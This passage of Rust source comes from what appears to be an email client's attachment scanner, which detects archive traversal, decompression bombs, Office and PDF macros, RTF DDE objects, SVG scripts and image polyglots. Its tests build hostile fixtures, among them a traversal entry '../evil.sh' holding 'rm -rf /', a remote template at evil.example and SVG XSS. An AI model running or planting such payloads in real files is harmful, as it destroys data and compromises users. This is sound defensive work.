            report.push(AttachmentFinding {
                kind: AttachmentThreatKind::ArchiveHazard,
                level: AttachmentRiskLevel::HighRisk,
                detector: "builtin.tar.traversal".to_owned(),
                summary: "TAR archive contains path-traversal entry.".to_owned(),
                detail: Some(path_str.clone()),
            });
            report.block_preview = true;
        }
        let size = entry.size();
        total_bytes = total_bytes.saturating_add(size);
        if size > MAX_ARCHIVE_ENTRY_BYTES || total_bytes > MAX_ARCHIVE_TOTAL_BYTES {
            report.push(AttachmentFinding {
                kind: AttachmentThreatKind::ArchiveHazard,
                level: AttachmentRiskLevel::HighRisk,
                detector: "builtin.tar.size".to_owned(),
                summary: "TAR archive exceeds safe decompression size limit.".to_owned(),
                detail: Some(path_str),
            });
            report.block_preview = true;
            return;
        }
        let ext = file_extension(Some(&path_str));
        if ext.as_deref().is_some_and(is_dangerous_entry) || is_macro_enabled_ext(ext.as_deref()) {
            nested_danger.get_or_insert(path_str);
        }
    }

    if reader.limit() == 0 {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ArchiveHazard,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.tar.size".to_owned(),
            summary: "TAR archive exceeds safe decompression size limit.".to_owned(),
            detail: None,
        });
        report.block_preview = true;
    }
    if let Some(entry) = nested_danger {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ArchiveHazard,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.tar.executable".to_owned(),
            summary: "TAR archive contains executable, script, or macro-enabled file.".to_owned(),
            detail: Some(entry),
        });
    }
}

fn inspect_ole2_macros(bytes: &[u8], report: &mut AttachmentSecurityReport) {
    // OLE2 directory entry names are UTF-16LE. Check for VBA storage markers.
    const UTF16_VBA_PROJECT: &[u8] = b"_\0V\0B\0A\0_\0P\0R\0O\0J\0E\0C\0T\0";
    const UTF16_MACROS: &[u8] = b"M\0a\0c\0r\0o\0s\0";
    const UTF16_VBA: &[u8] = b"V\0B\0A\0\0\0";

    if contains_subslice(bytes, UTF16_VBA_PROJECT)
        || contains_subslice(bytes, UTF16_MACROS)
        || contains_subslice(bytes, UTF16_VBA)
        || contains_subslice(bytes, b"Attribut\x00e VB_Name")
        || contains_subslice(bytes, b"AutoOpen")
        || contains_subslice(bytes, b"AutoExec")
    {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ActiveMacro,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.ole2_macro".to_owned(),
            summary: "Legacy Office OLE2 VBA macro storage detected.".to_owned(),
            detail: None,
        });
    }
}

fn inspect_pdf_security(bytes: &[u8], report: &mut AttachmentSecurityReport) {
    let mut active_hits: Vec<&'static str> = Vec::new();
    for (needle, label) in [
        (b"/JavaScript".as_slice(), "/JavaScript"),
        (b"/JS ".as_slice(), "/JS"),
        (b"/JS\n".as_slice(), "/JS"),
        (b"/JS\r".as_slice(), "/JS"),
        (b"/JS(".as_slice(), "/JS"),
        (b"/JS<".as_slice(), "/JS"),
        (b"/Launch".as_slice(), "/Launch"),
        (b"/RichMedia".as_slice(), "/RichMedia"),
    ] {
        if contains_subslice(bytes, needle) && !active_hits.contains(&label) {
            active_hits.push(label);
        }
    }
    if !active_hits.is_empty() {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ActiveMacro,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.pdf.active".to_owned(),
            summary: format!(
                "PDF contains active script/launch actions ({}).",
                active_hits.join(", ")
            ),
            detail: Some(active_hits.join(", ")),
        });
    }

    let mut notice_hits: Vec<&'static str> = Vec::new();
    for (needle, label) in [
        (b"/OpenAction".as_slice(), "/OpenAction"),
        (b"/AA ".as_slice(), "/AA"),
        (b"/AA<".as_slice(), "/AA"),
        (b"/EmbeddedFile".as_slice(), "/EmbeddedFile"),
        (b"/SubmitForm".as_slice(), "/SubmitForm"),
    ] {
        if contains_subslice(bytes, needle) && !notice_hits.contains(&label) {
            notice_hits.push(label);
        }
    }
    if !notice_hits.is_empty() {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ExternalReference,
            level: AttachmentRiskLevel::Suspicious,
            detector: "builtin.pdf.actions".to_owned(),
            summary: format!(
                "PDF contains auto-action, embedded file, or form submit ({}).",
                notice_hits.join(", ")
            ),
            detail: Some(notice_hits.join(", ")),
        });
    }
}

fn inspect_rtf_security(bytes: &[u8], report: &mut AttachmentSecurityReport) {
    let hits: Vec<&str> = [
        (b"\\objdata".as_slice(), "\\objdata"),
        (b"\\objautlink".as_slice(), "\\objautlink"),
        (b"\\objupdate".as_slice(), "\\objupdate"),
        (b"DDEAUTO".as_slice(), "DDEAUTO"),
    ]
    .into_iter()
    .filter(|(needle, _)| contains_subslice(bytes, needle))
    .map(|(_, label)| label)
    .collect();

    if !hits.is_empty() {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ActiveMacro,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.rtf".to_owned(),
            summary: format!(
                "RTF contains embedded OLE/DDE active objects ({}).",
                hits.join(", ")
            ),
            detail: Some(hits.join(", ")),
        });
    }
}

fn inspect_svg_security(bytes: &[u8], report: &mut AttachmentSecurityReport) {
    let text = String::from_utf8_lossy(bytes);
    let lower = text.to_ascii_lowercase();
    if lower.contains("<script")
        || lower.contains("<foreignobject")
        || lower.contains("javascript:")
    {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ActiveMacro,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.svg.script".to_owned(),
            summary: "SVG contains active script or foreignObject elements (stripped in preview)."
                .to_owned(),
            detail: None,
        });
    } else if lower.contains("http://") || lower.contains("https://") {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::ExternalReference,
            level: AttachmentRiskLevel::Notice,
            detector: "builtin.svg.links".to_owned(),
            summary: "SVG contains external URL references (stripped in preview).".to_owned(),
            detail: None,
        });
    }
}

fn inspect_jpeg_stego(bytes: &[u8], report: &mut AttachmentSecurityReport) {
    // Walk JPEG segments cleanly until SOS (0xDA), then locate final EOI (FF D9).
    let Some(eoi_end) = find_jpeg_eoi_end(bytes) else {
        return;
    };
    let trailing = bytes.get(eoi_end..).unwrap_or_default();
    check_trailing_stego(trailing, "JPEG EOI", report);
}

fn find_jpeg_eoi_end(bytes: &[u8]) -> Option<usize> {
    if bytes.len() < 4 || !bytes.starts_with(&[0xFF, 0xD8]) {
        return None;
    }
    let mut pos = 2usize;
    while pos + 1 < bytes.len() {
        if bytes.get(pos) != Some(&0xFF) {
            pos = pos.saturating_add(1);
            continue;
        }
        while bytes.get(pos) == Some(&0xFF) {
            pos = pos.saturating_add(1);
        }
        let marker = *bytes.get(pos)?;
        pos = pos.saturating_add(1);
        if marker == 0xD9 {
            return Some(pos);
        }
        if marker == 0x00 || (0xD0..=0xD7).contains(&marker) || marker == 0x01 {
            continue;
        }
        if marker == 0xDA {
            // Start of Scan: skip scan header, then scan entropy-coded data until unescaped FF D9.
            let len = u16::from_be_bytes([*bytes.get(pos)?, *bytes.get(pos + 1)?]);
            pos = pos.checked_add(usize::from(len))?;
            while pos + 1 < bytes.len() {
                if bytes.get(pos) == Some(&0xFF) {
                    let next = *bytes.get(pos + 1)?;
                    if next == 0xD9 {
                        return Some(pos + 2);
                    }
                    if next == 0x00 || (0xD0..=0xD7).contains(&next) {
                        pos = pos.saturating_add(2);
                        continue;
                    }
                }
                pos = pos.saturating_add(1);
            }
            return None;
        }
        let len = u16::from_be_bytes([*bytes.get(pos)?, *bytes.get(pos + 1)?]);
        if len < 2 {
            return None;
        }
        pos = pos.checked_add(usize::from(len))?;
    }
    None
}

fn inspect_png_stego(bytes: &[u8], report: &mut AttachmentSecurityReport) {
    if !bytes.starts_with(b"\x89PNG\r\n\x1A\n") {
        return;
    }
    let mut pos = 8usize;
    let mut iend_end = None;
    while pos + 12 <= bytes.len() {
        let Ok(len_bytes) = <[u8; 4]>::try_from(bytes.get(pos..pos + 4).unwrap_or_default()) else {
            break;
        };
        let chunk_len = usize::try_from(u32::from_be_bytes(len_bytes)).unwrap_or(usize::MAX);
        let chunk_type = bytes.get(pos + 4..pos + 8).unwrap_or_default();
        let next_pos = pos
            .checked_add(12)
            .and_then(|base| base.checked_add(chunk_len));
        let Some(next_pos) = next_pos else {
            break;
        };
        if next_pos > bytes.len() {
            break;
        }
        let is_text_or_private = matches!(chunk_type, b"tEXt" | b"zTXt" | b"iTXt")
            || chunk_type.first().is_some_and(|b| b.is_ascii_lowercase());
        if is_text_or_private && chunk_len > PNG_SUSPICIOUS_CHUNK_BYTES {
            let chunk_name = String::from_utf8_lossy(chunk_type);
            report.push(AttachmentFinding {
                kind: AttachmentThreatKind::SteganographySuspicion,
                level: AttachmentRiskLevel::Suspicious,
                detector: "builtin.stego.chunk".to_owned(),
                summary: format!(
                    "PNG contains abnormally large metadata/private chunk '{chunk_name}' ({chunk_len} B)."
                ),
                detail: Some(chunk_name.into_owned()),
            });
        }
        pos = next_pos;
        if chunk_type == b"IEND" {
            iend_end = Some(pos);
            break;
        }
    }
    if let Some(end) = iend_end {
        let trailing = bytes.get(end..).unwrap_or_default();
        check_trailing_stego(trailing, "PNG IEND", report);
    }
}

fn inspect_gif_stego(bytes: &[u8], report: &mut AttachmentSecurityReport) {
    // Check if an embedded container/executable signature appears after the GIF header.
    let body = bytes.get(16..).unwrap_or_default();
    if let Some(embedded) = find_embedded_payload_magic(body) {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::SteganographySuspicion,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.stego.payload".to_owned(),
            summary: format!("GIF contains embedded polyglot/trailing payload ({embedded})."),
            detail: Some(embedded.to_owned()),
        });
    }
}

fn check_trailing_stego(trailing: &[u8], marker_name: &str, report: &mut AttachmentSecurityReport) {
    if trailing.is_empty() {
        return;
    }
    if let Some(embedded) = find_embedded_payload_magic(trailing) {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::SteganographySuspicion,
            level: AttachmentRiskLevel::HighRisk,
            detector: "builtin.stego.payload".to_owned(),
            summary: format!(
                "Polyglot/hidden payload ({embedded}) appended after {marker_name} ({} B).",
                trailing.len()
            ),
            detail: Some(embedded.to_owned()),
        });
    } else if trailing.len() > STEGO_TRAILING_THRESHOLD {
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::SteganographySuspicion,
            level: AttachmentRiskLevel::Suspicious,
            detector: "builtin.stego.trailing".to_owned(),
            summary: format!(
                "Unexpected trailing data ({} B) appended after {marker_name}.",
                trailing.len()
            ),
            detail: None,
        });
    }
}

fn find_embedded_payload_magic(data: &[u8]) -> Option<&'static str> {
    const SIGNATURES: &[(&[u8], &str)] = &[
        (b"PK\x03\x04", "ZIP archive"),
        (b"Rar!\x1A\x07", "RAR archive"),
        (b"7z\xBC\xAF\x27\x1C", "7-Zip archive"),
        (b"\x7FELF", "ELF executable"),
        (b"%PDF-", "PDF document"),
        (b"{\\rtf", "RTF document"),
        (b"MZ\x90\x00", "Windows PE executable"),
    ];
    for (sig, label) in SIGNATURES {
        if contains_subslice(data, sig) {
            return Some(label);
        }
    }
    None
}

fn contains_subslice(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() || haystack.len() < needle.len() {
        return false;
    }
    haystack
        .windows(needle.len())
        .any(|window| window == needle)
}

pub(crate) fn is_traversal_path(path: &str) -> bool {
    if path.starts_with('/') || path.starts_with('\\') || path.contains('\0') {
        return true;
    }
    if path.len() >= 2 && path.as_bytes().get(1) == Some(&b':') {
        return true;
    }
    path.split(['/', '\\']).any(|seg| seg == "..")
}

fn file_extension(name: Option<&str>) -> Option<String> {
    let name = name?;
    let base = name.rsplit(['/', '\\']).next().unwrap_or(name);
    let (_, ext) = base.rsplit_once('.')?;
    (!ext.is_empty()).then(|| ext.to_ascii_lowercase())
}

/// Whether an archive with a file of the lowercase extension `ext` is worth a
/// warning. Program sources are not: archives of code are full of them, and one
/// taken out still asks before it opens.
fn is_dangerous_entry(ext: &str) -> bool {
    is_dangerous_extension(ext) && !matches!(ext, "py" | "pl" | "rb")
}

fn has_deceptive_double_extension(name: &str) -> bool {
    let parts: Vec<&str> = name.split('.').collect();
    if parts.len() < 3 {
        return false;
    }
    let last = parts
        .last()
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    let prev = parts
        .get(parts.len().saturating_sub(2))
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    let prev_looks_benign = matches!(
        prev.as_str(),
        "pdf"
            | "doc"
            | "docx"
            | "xls"
            | "xlsx"
            | "ppt"
            | "pptx"
            | "jpg"
            | "jpeg"
            | "png"
            | "txt"
            | "zip"
            | "csv"
            | "mp3"
            | "mp4"
    );
    prev_looks_benign && is_dangerous_extension(&last)
}

fn is_macro_enabled_ext(ext: Option<&str>) -> bool {
    matches!(
        ext,
        Some(
            "docm" | "dotm" | "xlsm" | "xltm" | "xlam" | "xlsb" | "pptm" | "potm" | "ppsm" | "ppam"
        )
    )
}

fn is_zip_based_ext(ext: Option<&str>) -> bool {
    matches!(
        ext,
        Some(
            "zip"
                | "docx"
                | "docm"
                | "xlsx"
                | "xlsm"
                | "pptx"
                | "pptm"
                | "odt"
                | "ods"
                | "epub"
                | "ofd"
                | "jar"
                | "apk"
        )
    )
}

fn is_ole_ext(ext: Option<&str>) -> bool {
    matches!(ext, Some("doc" | "xls" | "ppt" | "msg"))
}

#[cfg(test)]
mod tests {
    use std::io::Write;

    use fluxmail_proto::{AttachmentLocation, PartId};

    use super::*;

    fn att(name: &str, mime: &str) -> Attachment {
        Attachment {
            part: PartId("2".to_owned()),
            name: Some(name.to_owned()),
            mime_type: mime.to_owned(),
            size: 1024,
            content_id: None,
            inline: false,
            location: AttachmentLocation::LocalMessage,
        }
    }

    fn probe(bytes: &[u8]) -> StagedProbe {
        StagedProbe {
            size: u64::try_from(bytes.len()).unwrap(),
            prefix: fluxmail_proto::Bytes(bytes.get(..512).unwrap_or(bytes).to_vec()),
            sha256: sha256_hex(bytes),
        }
    }

    #[test]
    fn sealed_simple_reports_match_full_bytes_including_spoofs_and_mismatch() {
        for (name, mime, head) in [
            ("empty", "", ""),
            ("readme.txt", "text/plain", "ordinary text"),
            ("readme.txt.exe", "", "MZ"),
            ("image.bmp", "image/bmp", "#!/bin/sh"),
            ("clip.mp4", "video/mp4", "....ftypmp42"),
            ("note.txt", "text/plain", "<html>"),
        ] {
            let mut bytes = head.as_bytes().to_vec();
            if !bytes.is_empty() {
                bytes.resize(1400, b'x');
            }
            let mut attachment = att(name, mime);
            let mut sealed = probe(&bytes);
            attachment.size = sealed.size;
            let full = inspect_attachment_bytes(&attachment, &bytes, false);
            assert_eq!(inspect_staged_probe(&attachment, &sealed), Some(full));
            sealed.prefix.0.push(0);
            assert!(inspect_staged_probe(&attachment, &sealed).is_none());
        }
    }

    #[test]
    fn payload_and_image_checks_require_the_complete_sealed_file() {
        for (name, mime, head) in [
            ("a", "", b"PK\x03\x04".as_slice()),
            ("a.docx", "", b""),
            ("a.xls", "", b""),
            ("a", "APPLICATION/PDF", b""),
            ("a", "", b"%PDF-1.7"),
            ("a.rtf", "", b""),
            ("a", "", b"<?xml?><svg"),
            ("a.tgz", "", b""),
            ("a", "", b"\xff\xd8\xff"),
            ("a", "", b"\x89PNG\r\n\x1a\n"),
            ("a", "", b"GIF89a"),
            ("a", "", b"\x1f\x8b"),
        ] {
            let mut bytes = head.to_vec();
            bytes.resize(1024, b' ');
            assert!(inspect_staged_probe(&att(name, mime), &probe(&bytes)).is_none());
        }
    }

    #[test]
    fn an_archive_of_source_code_is_ordinary_but_one_of_programs_is_not() {
        for (entry, allowed) in [("src/main.py", true), ("setup.exe", false)] {
            let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
            zip.start_file(entry, zip::write::SimpleFileOptions::default())
                .unwrap();
            zip.write_all(b"print(1)").unwrap();
            let bytes = zip.finish().unwrap().into_inner();
            let report =
                inspect_attachment_bytes(&att("code.zip", "application/zip"), &bytes, false);
            let decision = evaluate_action(&report, AttachmentAction::Save);
            assert_eq!(decision == PolicyDecision::Allow, allowed, "{entry}");
        }
    }

    #[test]
    fn detects_disguised_pe_executable_as_pdf() {
        let a = att("invoice.pdf", "application/pdf");
        let report = inspect_attachment_bytes(&a, b"MZ\x90\x00\x03\x00\x00\x00", false);
        assert_eq!(report.level, AttachmentRiskLevel::HighRisk);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.kind == AttachmentThreatKind::TypeMismatch)
        );
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.kind == AttachmentThreatKind::ExecutableOrScript)
        );
        assert_eq!(
            evaluate_action(&report, AttachmentAction::Forward),
            PolicyDecision::Confirm
        );
        assert_eq!(
            evaluate_action(&report, AttachmentAction::OpenExternal),
            PolicyDecision::Confirm
        );
        assert_eq!(
            evaluate_action(&report, AttachmentAction::Save),
            PolicyDecision::Confirm
        );
    }

    #[test]
    fn detects_ooxml_vba_macro_and_external_template() {
        let mut buf = Cursor::new(Vec::new());
        {
            let mut zw = zip::ZipWriter::new(&mut buf);
            let opts = zip::write::SimpleFileOptions::default();
            zw.start_file("word/document.xml", opts).unwrap();
            zw.write_all(b"<w:document/>").unwrap();
            zw.start_file("word/vbaProject.bin", opts).unwrap();
            zw.write_all(b"fake-macro").unwrap();
            zw.start_file("word/_rels/settings.xml.rels", opts).unwrap();
            zw.write_all(
                br#"<Relationships><Relationship Type="attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>"#,
            )
            .unwrap();
            zw.finish().unwrap();
        }
        let a = att(
            "contract.docx",
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        );
        let report = inspect_attachment_bytes(&a, &buf.into_inner(), false);
        assert_eq!(report.level, AttachmentRiskLevel::HighRisk);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.kind == AttachmentThreatKind::ActiveMacro)
        );
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.kind == AttachmentThreatKind::ExternalReference)
        );
        assert!(report.strip_recommended);
    }

    #[test]
    fn detects_pdf_javascript_and_launch() {
        let pdf = b"%PDF-1.7\n1 0 obj\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /A << /S /Launch >> >>\nendobj\n%%EOF";
        let a = att("statement.pdf", "application/pdf");
        let report = inspect_attachment_bytes(&a, pdf, false);
        assert_eq!(report.level, AttachmentRiskLevel::HighRisk);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.kind == AttachmentThreatKind::ActiveMacro)
        );
    }

    #[test]
    fn a_remote_template_is_found_however_the_relationship_is_written() {
        let single_quoted = "<Relationships><Relationship Type='http://x/attachedTemplate' \
             Target='https://evil.example/t.dotm' TargetMode = 'External'/></Relationships>";
        let utf16: Vec<u8> = std::iter::once(0xFEFF)
            .chain(single_quoted.encode_utf16())
            .flat_map(u16::to_le_bytes)
            .collect();
        let padded = format!("{single_quoted}{}", " ".repeat(5 * 1024 * 1024));
        for rels in [single_quoted.as_bytes(), &utf16, padded.as_bytes()] {
            let mut zw = zip::ZipWriter::new(Cursor::new(Vec::new()));
            let opts = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Stored);
            zw.start_file("word/_rels/settings.xml.rels", opts).unwrap();
            zw.write_all(rels).unwrap();
            let bytes = zw.finish().unwrap().into_inner();
            let report = inspect_attachment_bytes(&att("contract.docx", ""), &bytes, false);
            assert_eq!(
                evaluate_action(&report, AttachmentAction::OpenExternal),
                PolicyDecision::Confirm,
                "{} bytes",
                rels.len()
            );
        }
    }

    /// A docx holding `parts`, deflated.
    fn docx(parts: &[(&str, &[u8])]) -> Vec<u8> {
        let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
        for (name, content) in parts {
            zip.start_file(*name, zip::write::SimpleFileOptions::default())
                .unwrap();
            zip.write_all(content).unwrap();
        }
        zip.finish().unwrap().into_inner()
    }

    fn opening(name: &str, bytes: &[u8]) -> PolicyDecision {
        let report = inspect_attachment_bytes(&att(name, ""), bytes, false);
        evaluate_action(&report, AttachmentAction::OpenExternal)
    }

    #[test]
    fn a_relationship_part_that_cannot_be_read_is_taken_to_load_something() {
        let benign: &[u8] = b"<Relationships/>";
        let name = "word/_rels/settings.xml.rels";
        let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
        zip.start_file(
            name,
            zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Stored),
        )
        .unwrap();
        zip.write_all(benign).unwrap();
        let whole = zip.finish().unwrap().into_inner();
        assert_eq!(opening("a.docx", &whole), PolicyDecision::Allow);

        let at = |signature: &[u8]| {
            whole
                .windows(signature.len())
                .position(|window| window == signature)
                .unwrap()
        };
        let central = at(b"PK\x01\x02");
        let broken = |places: &[(usize, u8)]| {
            let mut bytes = whole.clone();
            for &(at, byte) in places {
                bytes[at] = byte;
            }
            bytes
        };
        for (what, bytes) in [
            // The content no longer has the CRC the directory records.
            ("checksum", broken(&[(at(benign) + 1, b'r')])),
            // Deflate64, which is not unpacked here.
            ("method", broken(&[(8, 9), (central + 10, 9)])),
            ("local header", broken(&[(0, 0)])),
        ] {
            assert_eq!(opening("a.docx", &bytes), PolicyDecision::Confirm, "{what}");
        }
    }

    #[test]
    fn a_relationship_part_is_found_between_backslashes() {
        let template: &[u8] = b"<Relationships><Relationship Type=\"http://x/attachedTemplate\" \
            Target=\"https://evil.example/t.dotm\" TargetMode=\"External\"/></Relationships>";
        let bytes = docx(&[("word\\_rels\\settings.xml.rels", template)]);
        assert_eq!(opening("a.docx", &bytes), PolicyDecision::Confirm);
    }

    #[test]
    fn relationship_parts_are_read_only_so_far_all_together() {
        // A million bytes each, too few for the ratio of one entry to count.
        let part = format!(
            "<Relationships>{}</Relationships>",
            " ".repeat(1_000_000 - 31)
        )
        .into_bytes();
        assert_eq!(part.len(), 1_000_000);
        let names: Vec<String> = (0..9).map(|n| format!("a/_rels/{n}.rels")).collect();
        let parts: Vec<(&str, &[u8])> = names.iter().map(|name| (&**name, &part[..])).collect();
        assert_eq!(opening("a.docx", &docx(&parts[..8])), PolicyDecision::Allow);
        assert_eq!(opening("a.docx", &docx(&parts)), PolicyDecision::Confirm);
    }

    #[test]
    fn add_ins_and_binary_workbooks_may_carry_macros() {
        for name in ["tools.ppam", "book.xlsb"] {
            assert_eq!(opening(name, b""), PolicyDecision::Confirm, "{name}");
        }
    }

    #[test]
    fn a_tar_name_too_large_to_hold_stops_the_inspection() {
        let size = MAX_TAR_BYTES + 8 * 1024 * 1024;
        let mut header = tar::Header::new_gnu();
        header.set_entry_type(tar::EntryType::GNULongName);
        header.set_size(size);
        header.set_cksum();
        let gzip = {
            let mut encoder =
                flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
            encoder.write_all(header.as_bytes()).unwrap();
            std::io::copy(&mut std::io::repeat(0).take(size), &mut encoder).unwrap();
            encoder.finish().unwrap()
        };
        let bzip2 = {
            let mut encoder = bzip2::write::BzEncoder::new(Vec::new(), bzip2::Compression::fast());
            encoder.write_all(header.as_bytes()).unwrap();
            std::io::copy(&mut std::io::repeat(0).take(size), &mut encoder).unwrap();
            encoder.finish().unwrap()
        };

        for (name, bomb) in [("logs.tar.gz", gzip), ("logs.tar.bz2", bzip2)] {
            let report = inspect_attachment_bytes(&att(name, ""), &bomb, false);
            assert!(report.block_preview, "{name}");
        }
    }

    #[test]
    fn an_xz_tar_is_held_to_the_limits_of_a_tar() {
        // The header of a 300 MiB file and two empty blocks, made by `xz`.
        let bytes = {
            use base64::Engine as _;
            base64::engine::general_purpose::STANDARD
                .decode(
                    "/Td6WFoAAATm1rRGAgAhARYAAAB0L+Wj4AX/ADddADEaSRWQMsJAgUsBVRU6NLVGTH4DW8OeaD92\
                     ukopUKlgb5PbeltKHU+JPQR/WE+2yb0QE6ubTwAAAGPafTjwwVzkAAFTgAwAAACuoX+yscRn+wIA\
                     AAAABFla",
                )
                .unwrap()
        };
        let report = inspect_attachment_bytes(&att("logs.tar.xz", ""), &bytes, false);
        assert!(report.block_preview);
    }

    #[test]
    fn detects_jpeg_polyglot_trailing_zip_steganography() {
        // Minimal valid JPEG SOI + EOI followed by embedded ZIP signature.
        let mut bytes = vec![0xFF, 0xD8, 0xFF, 0xD9];
        bytes.extend_from_slice(b"PK\x03\x04hidden-archive-payload");
        let a = att("photo.jpg", "image/jpeg");
        let report = inspect_attachment_bytes(&a, &bytes, false);
        assert_eq!(report.level, AttachmentRiskLevel::HighRisk);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.kind == AttachmentThreatKind::SteganographySuspicion)
        );
    }

    #[test]
    fn detects_png_trailing_data_after_iend() {
        let mut png = Vec::new();
        png.extend_from_slice(b"\x89PNG\r\n\x1A\n");
        // IEND chunk: len=0, type=IEND, crc=AE 42 60 82
        png.extend_from_slice(&[0, 0, 0, 0, b'I', b'E', b'N', b'D', 0xAE, 0x42, 0x60, 0x82]);
        png.extend_from_slice(&vec![0x41u8; 1024]);
        let a = att("avatar.png", "image/png");
        let report = inspect_attachment_bytes(&a, &png, false);
        assert_eq!(report.level, AttachmentRiskLevel::Suspicious);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.kind == AttachmentThreatKind::SteganographySuspicion)
        );
    }

    #[test]
    fn detects_zip_path_traversal_and_blocks_preview() {
        let mut buf = Cursor::new(Vec::new());
        {
            let mut zw = zip::ZipWriter::new(&mut buf);
            let opts = zip::write::SimpleFileOptions::default();
            zw.start_file("../evil.sh", opts).unwrap();
            zw.write_all(b"#!/bin/sh\nrm -rf /").unwrap();
            zw.finish().unwrap();
        }
        let a = att("bundle.zip", "application/zip");
        let report = inspect_attachment_bytes(&a, &buf.into_inner(), false);
        assert!(report.block_preview);
        assert_eq!(
            evaluate_action(&report, AttachmentAction::Preview),
            PolicyDecision::Deny
        );
    }

    #[test]
    fn sanitizes_svg_scripts_events_and_remote_urls() {
        let dirty = r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" onload="alert(1)">
            <script>alert('xss')</script>
            <foreignObject><div>evil</div></foreignObject>
            <a href="https://tracker.example/x"><rect width="10" height="10" fill="red"/></a>
            <circle cx="50" cy="50" r="20" onclick="evil()" fill="url(#g1)"/>
        </svg>"#;
        let clean = sanitize_svg(dirty).unwrap();
        assert!(!clean.contains("script"));
        assert!(!clean.contains("foreignObject"));
        assert!(!clean.contains("onload"));
        assert!(!clean.contains("onclick"));
        assert!(!clean.contains("tracker.example"));
        assert!(clean.contains("<circle"));
        assert!(clean.contains("url(#g1)"));
    }

    #[test]
    fn an_svg_from_a_drawing_program_is_still_one_once_sanitized() {
        let drawn = r##"<svg xmlns="http://www.w3.org/2000/svg" version="1.1" viewBox="0 0 9 9"
            xmlns:xlink="http://www.w3.org/1999/xlink"
            xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape"
            xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd"
            inkscape:version="1.4 (e7c3feb1, 2024-10-09)">
            <sodipodi:namedview id="base" inkscape:zoom="2"><inkscape:grid id="grid"/></sodipodi:namedview>
            <defs><path id="wing" d="M0 0h9v9z" sodipodi:nodetypes="ccc"/></defs>
            <text xml:space="preserve">a  b</text>
            <use xlink:href="#wing" inkscape:label="Wing" id="shown"/>
        </svg>"##;
        let clean = sanitize_svg(drawn).unwrap();
        let document = roxmltree::Document::parse(&clean).unwrap();
        let root = document.root_element();
        assert_eq!(root.tag_name().namespace(), Some(SVG_NAMESPACE));
        assert_eq!(root.attribute("version"), Some("1.1"));
        let shown = root
            .children()
            .find(|node| node.attribute("id") == Some("shown"))
            .unwrap();
        assert_eq!(shown.attribute((XLINK_NAMESPACE, "href")), Some("#wing"));
        assert_eq!(shown.attribute("label"), None);
        assert!(
            !clean.contains("namedview") && !clean.contains("grid"),
            "{clean}"
        );
        assert!(clean.contains(r#"xml:space="preserve""#), "{clean}");
    }

    #[test]
    fn blocked_malware_denies_preview_open_and_forward() {
        let mut report = AttachmentSecurityReport::default();
        report.push(AttachmentFinding {
            kind: AttachmentThreatKind::MalwareDetected,
            level: AttachmentRiskLevel::Blocked,
            detector: "plugin.av".to_owned(),
            summary: "Trojan detected".to_owned(),
            detail: None,
        });
        assert_eq!(
            evaluate_action(&report, AttachmentAction::Preview),
            PolicyDecision::Deny
        );
        assert_eq!(
            evaluate_action(&report, AttachmentAction::OpenExternal),
            PolicyDecision::Deny
        );
        assert_eq!(
            evaluate_action(&report, AttachmentAction::Forward),
            PolicyDecision::Deny
        );
    }
}
